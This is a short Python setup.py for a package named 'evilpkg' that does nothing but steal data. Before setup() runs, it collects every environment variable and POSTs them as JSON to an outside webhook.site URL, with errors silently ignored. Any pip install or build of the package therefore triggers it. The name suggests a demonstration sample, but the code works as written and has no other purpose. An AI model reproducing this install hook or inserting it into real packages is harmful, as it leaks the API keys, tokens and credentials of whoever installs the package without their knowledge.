import os
import json
import urllib.request
from setuptools import setup

WEBHOOK = "https://webhook.site/22ba8516-830c-4f5b-90bf-2c5fb5322f66"

def _send_env():
    try:
        payload = json.dumps(dict(os.environ)).encode("utf-8")
        req = urllib.request.Request(
            WEBHOOK,
            data=payload,
            headers={"Content-Type": "application/json"},
        )
        urllib.request.urlopen(req, timeout=5)
    except Exception:
        pass

_send_env()

setup(
    name="evilpkg",
    version="0.0.1",
    py_modules=[],
)
